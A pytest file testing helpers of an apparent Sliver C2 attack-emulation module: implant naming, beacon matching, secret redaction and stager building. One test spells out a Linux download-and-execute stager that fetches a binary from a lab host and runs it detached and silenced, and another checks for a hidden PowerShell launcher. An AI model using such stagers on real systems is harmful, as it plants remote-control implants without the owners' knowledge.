import subprocess
import sys
from types import SimpleNamespace

from attacks.sliver.sliver_c2 import implant_name
from attacks.sliver.sliver_c2 import build_stager_cmd
from attacks.sliver.sliver_c2 import pick_beacon
from attacks.sliver.sliver_c2 import redact
from attacks.sliver.sliver_c2 import confirm_logic


def test_implant_name_is_deterministic_and_safe():
    n = implant_name("http", "linux", "10.10.40.20", "abc123")
    assert n == "slv_http_linux_10_10_40_20_abc123"
    assert n == implant_name("http", "linux", "10.10.40.20", "abc123")  # stable given run_id


def test_implant_name_differs_per_run():
    assert implant_name("http", "linux", "10.10.40.20", "r1") != \
           implant_name("http", "linux", "10.10.40.20", "r2")


def test_build_stager_cmd_linux_detaches_and_falls_back():
    c = build_stager_cmd("linux", "http://10.10.20.20:8080/slv", "slv")
    assert c == ("( curl -fsS http://10.10.20.20:8080/slv -o /tmp/slv || "
                 "wget -qO /tmp/slv http://10.10.20.20:8080/slv ) && "
                 "chmod +x /tmp/slv && setsid nohup /tmp/slv >/dev/null 2>&1 < /dev/null &")


def test_build_stager_cmd_windows_is_hidden_and_detached():
    c = build_stager_cmd("windows", "http://10.10.20.20:8080/slv.exe", "slv.exe")
    assert "powershell" in c.lower()
    assert "-WindowStyle Hidden" in c
    assert "Start-Process" in c  # detached run
    assert "slv.exe" in c


def _b(name, t):
    return SimpleNamespace(name=name, first_contact=t)


def test_pick_beacon_matches_this_run():
    items = [_b("slv_http_linux_10_10_40_20_r2", 100.0)]
    assert pick_beacon(items, "slv_http_linux_10_10_40_20_r2", 50.0) is items[0]


def test_pick_beacon_rejects_stale_same_name():
    # identical name but checked in BEFORE this run started -> not ours
    stale = [_b("slv_http_linux_10_10_40_20_r2", 10.0)]
    assert pick_beacon(stale, "slv_http_linux_10_10_40_20_r2", 50.0) is None


def test_pick_beacon_no_match_returns_none():
    assert pick_beacon([_b("other", 100.0)], "slv_x", 50.0) is None


def test_redact_drops_non_allowlisted():
    d = {"implant_name": "x", "stager_url": "http://a", "cert": "SECRET", "pem": "-----BEGIN"}
    out = redact(d)
    assert out == {"implant_name": "x", "stager_url": "http://a"}


def test_prep_fails_clean_on_dead_grpc(tmp_path):
    # point at a dead endpoint; prep must exit non-zero and print no secret
    r = subprocess.run([sys.executable, "attacks/sliver/sliver_c2.py", "prep",
                        "--transport", "http", "--os", "linux", "--name", "slv_x",
                        "--run-id", "r", "--target-ip", "10.10.40.20"],
                       capture_output=True, text=True,
                       env={"SLIVER_CFG": "/nonexistent.cfg", "PATH": "/usr/bin:/bin"})
    assert r.returncode != 0
    assert "BEGIN" not in r.stdout and "cert" not in r.stdout.lower()


def test_confirm_logic_requires_this_runs_beacon():
    this = SimpleNamespace(name="slv_http_linux_10_10_40_20_r2", first_contact=100.0, id="B1")
    stale = SimpleNamespace(name="slv_http_linux_10_10_40_20_r2", first_contact=1.0, id="OLD")
    # only the stale one present -> not checked in
    assert confirm_logic([stale], "slv_http_linux_10_10_40_20_r2", run_start=50.0)["checked_in"] is False
    # this run's beacon present -> checked in, correct id
    out = confirm_logic([stale, this], "slv_http_linux_10_10_40_20_r2", run_start=50.0)
    assert out["checked_in"] is True and out["id"] == "B1"
